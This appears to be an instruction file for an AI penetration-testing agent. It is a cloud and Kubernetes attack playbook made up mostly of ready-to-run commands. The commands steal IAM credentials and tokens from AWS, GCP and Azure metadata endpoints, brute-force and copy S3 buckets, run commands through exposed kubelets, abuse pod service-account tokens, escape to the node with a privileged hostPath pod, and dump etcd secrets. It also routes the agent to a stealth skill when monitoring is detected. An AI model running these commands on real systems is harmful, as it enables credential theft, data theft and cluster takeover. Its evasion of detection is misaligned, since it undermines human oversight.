---
name: cloud-k8s
description: Cloud and Kubernetes attacks — IMDS exploitation, S3/GCS/Azure blob enumeration, K8s RBAC abuse, pod escape, service-account token abuse, EKS/GKE/AKS paths. Load for cloud or container infrastructure.
---
# SKILL: cloud-k8s
SCOPE: Cloud IMDS exploitation → S3/GCS/Azure blob enum → K8s RBAC abuse →
       pod escape → service account token abuse → EKS/GKE/AKS attack paths.
Load when target hosts on AWS/GCP/Azure or when K8s cluster ports are reachable.

---
## PHASE 0 — CLOUD PROVIDER DETECTION

  # Check IMDS from SSRF context or post-compromise host:
  curl -s -m 3 http://169.254.169.254/latest/meta-data/    # AWS
  curl -s -m 3 -H "Metadata-Flavor: Google" http://metadata.google.internal/  # GCP
  curl -s -m 3 -H "Metadata:true" "http://169.254.169.254/metadata/instance?api-version=2021-02-01"  # Azure

  # From SSRF (try each via the vulnerable parameter):
  http://169.254.169.254/latest/meta-data/iam/security-credentials/  # AWS
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/  # GCP

---
## § AWS ATTACK PATHS

### IMDS v1 (no token required — HIGH SEVERITY)
  # From SSRF or post-compromise:
  curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
  # Returns role name, then:
  curl http://169.254.169.254/latest/meta-data/iam/security-credentials/{{ROLE_NAME}}
  # Returns: AccessKeyId, SecretAccessKey, Token — use as AWS creds

  # Configure temporary creds:
  export AWS_ACCESS_KEY_ID="ASIA..."
  export AWS_SECRET_ACCESS_KEY="..."
  export AWS_SESSION_TOKEN="..."

### IMDS v2 (requires PUT token — but worth trying if v1 is mitigated)
  TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
    -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
  curl -H "X-aws-ec2-metadata-token: $TOKEN" \
    http://169.254.169.254/latest/meta-data/iam/security-credentials/

### With IAM Credentials — Privilege Enumeration
  aws sts get-caller-identity        # Who am I?
  aws iam list-attached-user-policies --user-name {{USER}}
  aws iam list-attached-role-policies --role-name {{ROLE}}
  aws iam get-policy-version --policy-arn {{ARN}} --version-id v1

### S3 Bucket Enumeration
  # Public buckets:
  aws s3 ls s3://{{BUCKET_NAME}} --no-sign-request
  # With creds:
  aws s3 ls                           # List all accessible buckets
  aws s3 ls s3://{{BUCKET}} --recursive | head -50
  aws s3 cp s3://{{BUCKET}}/sensitive.txt /tmp/

  # Find buckets by company name:
  for b in {{COMPANY}} {{COMPANY}}-dev {{COMPANY}}-prod {{COMPANY}}-backup; do
    aws s3 ls s3://$b --no-sign-request 2>/dev/null && echo "FOUND: $b"
  done

### AssumeRole / Privilege Escalation
  aws sts assume-role --role-arn arn:aws:iam::{{ACCOUNT}}:role/{{ROLE}} --role-session-name hack
  # New credentials returned — configure and enumerate again

### ECS / Lambda Metadata
  # ECS task:
  curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
  # Lambda (via SSRF): same IMDS endpoint

---
## § GCP ATTACK PATHS

### Metadata Endpoint (from SSRF or host)
  curl -H "Metadata-Flavor: Google" \
    http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
  # Returns: access_token + expiry

  curl -H "Metadata-Flavor: Google" \
    http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email

### With OAuth Token — Enumerate
  # List projects:
  curl -H "Authorization: Bearer {{TOKEN}}" \
    https://cloudresourcemanager.googleapis.com/v1/projects
  # List GCS buckets:
  curl -H "Authorization: Bearer {{TOKEN}}" \
    https://storage.googleapis.com/storage/v1/b?project={{PROJECT_ID}}
  # Read bucket:
  curl -H "Authorization: Bearer {{TOKEN}}" \
    https://storage.googleapis.com/storage/v1/b/{{BUCKET}}/o

---
## § AZURE ATTACK PATHS

### IMDS
  curl -H "Metadata:true" \
    "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
  # Returns: access_token for Azure Resource Manager

### With Token — Enumerate
  # List subscriptions:
  curl -H "Authorization: Bearer {{TOKEN}}" \
    https://management.azure.com/subscriptions?api-version=2020-01-01
  # List storage accounts:
  curl -H "Authorization: Bearer {{TOKEN}}" \
    "https://management.azure.com/subscriptions/{{SUB_ID}}/providers/Microsoft.Storage/storageAccounts?api-version=2021-02-01"

---
## § KUBERNETES ATTACK PATHS

### Port Discovery
  # API server: 6443 (kubectl), 8443 (old), 443
  # Kubelet: 10250 (exec), 10255 (read-only, no auth — if enabled)
  # etcd: 2379 (high value)
  # Dashboard: 8001, 30000-32767 (NodePort)

### Anonymous API Check
  kubectl --server=https://{{K8S_IP}}:6443 --insecure-skip-tls-verify get pods 2>/dev/null
  curl -sk https://{{K8S_IP}}:6443/api/v1/pods

### Kubelet Remote Exec (10250 — no auth if misconfigured)
  # List pods:
  curl -sk https://{{K8S_IP}}:10250/pods | python3 -m json.tool | grep '"name"' | head -20
  # Execute in pod:
  curl -sk https://{{K8S_IP}}:10250/run/{{NAMESPACE}}/{{POD_NAME}}/{{CONTAINER}} \
    -d "cmd=id"

### Service Account Token Abuse (from inside pod)
  # Default SA token location:
  cat /var/run/secrets/kubernetes.io/serviceaccount/token
  # Use token to hit API server:
  TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
  curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/pods

### Pod Escape to Node
  # If SA has create pods + privileged:
  # Create privileged pod with host path mount:
  cat <<EOF | kubectl apply -f -
  apiVersion: v1
  kind: Pod
  metadata: {name: pwn}
  spec:
    hostPID: true
    hostNetwork: true
    containers:
    - name: pwn
      image: alpine
      securityContext: {privileged: true}
      volumeMounts:
      - mountPath: /host
        name: host
      command: ["/bin/sh","-c","chroot /host /bin/bash"]
    volumes:
    - name: host
      hostPath: {path: /}
  EOF

### etcd Access (2379 — no auth)
  etcdctl --endpoints=https://{{K8S_IP}}:2379 --insecure-skip-tls-verify get / --prefix --keys-only | head -20
  # Dump secrets:
  etcdctl --endpoints=https://{{K8S_IP}}:2379 get /registry/secrets/ --prefix 2>/dev/null | strings

---
## ROUTING
  IAM creds with high privileges → enumerate + document (finding-qualification)
  K8s cluster compromise        → privilege-escalation (host escape) or post-exploitation
  EDR/monitoring detected       → opsec-stealth/SKILL.md
